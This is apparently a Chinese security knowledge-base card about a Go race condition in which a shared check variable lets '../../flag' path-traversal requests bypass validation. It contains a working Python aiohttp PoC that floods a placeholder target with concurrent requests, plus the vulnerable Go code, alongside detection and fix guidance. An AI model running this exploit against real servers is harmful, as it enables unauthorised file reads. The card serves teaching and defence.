---
id: web-generic-race-condition-go-shared-check-variable-path-bypass
title: Go 闭包共享校验变量复用导致条件竞争绕过路径检查（read 接口并发读 ../../flag）
type: scenario
domain: web
path: web/generic/race-condition
technique: go-shared-error-variable-check-race-bypass
tags:
- go
- race-condition
- toctou
- shared-variable
- path-traversal
- check-bypass
- concurrency
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1020
  verified_at: '2026-12-10T02:33:55+08:00'
  notes: 已对照原文Go源码与图20-23核对：main中safe为闭包共享变量，/read用if safe=blackJack(name);safe!=nil赋值后判断，并发合法请求写nil可让../../flag通过检查，filepath.Join保留..穿越，aiohttp并发脚本命中flag，均一致；无sources/URL；未实测PoC
url: /docs/web/generic/race-condition/web-generic-race-condition-go-shared-check-variable-path-bypass/
draft: false
kb_aliases:
- Go 条件竞争绕过
- safe 变量竞争
- 共享校验结果竞争
- check 与 use 竞争
- 路径检查绕过
- TOCTOU Go
---

## 一句话结论

Go 服务把校验结果存进 `main` 中定义的共享变量 `safe`，多个 handler 闭包用 `safe = blackJack(name)`（赋值给捕获变量而非 `:=` 局部变量）后立刻判断 `safe != nil`；并发请求时一个合法请求把 `safe` 写成 `nil`，另一个带 `../../flag` 的非法请求在“赋值—判断”窗口内读到 `nil` 即通过检查，随后 `filepath.Join("notes", name)` 仍会把 `..` 规范化保留为父目录路径，成功读取工作目录外的文件。

## 原理

- **共享变量**：`main()` 中 `safe := blackJack("/flag")` 定义了一个被闭包捕获的变量；`/read` handler 内
  `if safe = blackJack(name); safe != nil { 拒绝; return }`
  使用 `=` 而非 `:=`，因此每个并发请求都在写同一个共享 `safe`，没有 mutex/原子性保护。
- **“检查—使用”窗口**：请求 A（合法 name）执行 `safe = nil`；请求 B（`name=../../flag`）执行 `safe = error` 后立即读 `safe`。若 B 的写入与读取之间被 A 的 `safe = nil` 覆盖（或 B 读到其他请求写入的 `nil`），B 的 `safe != nil` 为假，检查被跳过。
- **路径穿越仍生效**：通过检查后 `os.Open(filepath.Join("notes", name))`；`filepath.Join` 会做 `Clean`，`notes/../../flag` 被规范化为 `../flag`（相对工作目录的上一级），并不会拒绝 `..`，因此读到 notes 目录之外（本题为 `/flag` 或工作目录上层）。
- **为什么需要高并发**：竞态窗口极小，需大量并发请求反复触发；本题用 aiohttp 同时发送 100 个合法 name 与 100 个非法 name，循环尝试数百轮直到命中。

## 触发条件

- Go Web 服务中存在跨 goroutine 共享的可变变量保存“校验结果/错误”，handler 内用 `=` 赋值后立即判断（或 check 与 use 之间变量可被其他请求修改）。
- 两个请求分别产生“成功（nil）”与“失败（error）”的校验结果，且失败请求的后续操作危险（文件读取、命令执行、权限变更等）。
- 路径拼接使用 `filepath.Join` 且未拦截 `..`，或后续产生危险操作。
- 攻击者能并发发送足够多的请求以命中窗口。

## 利用步骤

1. 审计代码发现 `main` 中的 `safe` 被 `/read` 闭包用 `safe = ...` 复用，判断与使用之间无同步。
2. 构造合法请求 `?name=anything` 与非法的穿越请求 `?name=../../flag`。
3. 用并发客户端（aiohttp/asyncio）同时、成对、大量地发送两类请求，循环重试。
4. 检测响应中是否出现目标文件内容（如 `flag{`），命中即停止。

## PoC

```python
import aiohttp, asyncio

BASE = 'http://target'
READ = f'{BASE}/read'
VALID = '?name=anything'
INVALID = '?name=../../flag'
JOBS = 100

async def get(session, param):
    async with session.get(READ + param) as r:
        return await r.text()

async def round_(session):
    tasks = []
    for _ in range(JOBS):
        tasks.append(get(session, VALID))
        tasks.append(get(session, INVALID))
    return await asyncio.gather(*tasks)

async def main():
    async with aiohttp.ClientSession() as s:
        await s.get(BASE)
        while True:
            for result in await round_(s):
                if 'flag{' in result:
                    print(result)
                    return

asyncio.run(main())
```

```go
// 漏洞代码形态
safe := blackJack("/flag") // 共享变量
http.HandleFunc("/read", func(w http.ResponseWriter, r *http.Request) {
    name := r.URL.Query().Get("name")
    if safe = blackJack(name); safe != nil { // 赋值给共享变量后立即判断
        renderError(w, safe.Error(), http.StatusBadRequest)
        return
    }
    file, _ := os.Open(filepath.Join("notes", name)) // name=../../flag 穿越
    // ...
})
```

## 变体与关联

- 变体：共享变量可以是 `error`、`bool`、用户对象、权限标志等；只要“校验结果”被跨请求复用且无同步，就存在同类窗口。
- 变体：即使使用局部变量，如果“检查文件名”与“打开文件”之间被其它途径替换（符号链接、重命名），也是 TOCTOU（见 race-condition 目录下的 save-before-check 卡）。
- 关联：[[web-golang-filepath-join-clean-traversal-misconception]]（`filepath.Join` 的 Clean 并不阻止 `..` 穿越的认知误区）；[[web-generic-race-condition-pickle-audit-save-before-check-toctou]]（check 与 use 之间的竞态同类）。

## 检测与防御

- 检测：日志中出现大量并发 `/read?name=../../` 与合法 name 交替请求；响应中出现文件内容片段或 5xx 抖动。
- 检测：代码审计关注 handler 闭包中对 `main`/外层变量的 `=` 赋值与后续判断，特别是 `if safe = f(x); safe != nil` 形式。
- 修复：校验结果使用 handler 内局部变量（`:=`）；不要跨请求共享可变状态；必须共享时加锁或使用 `sync/atomic`。
- 加固：路径参数校验用 `filepath.Clean` 后强制前缀包含目标目录（`strings.HasPrefix` + `filepath.Rel`），拒绝 `..`；Go 编译/测试开启 `-race` 检测数据竞争。
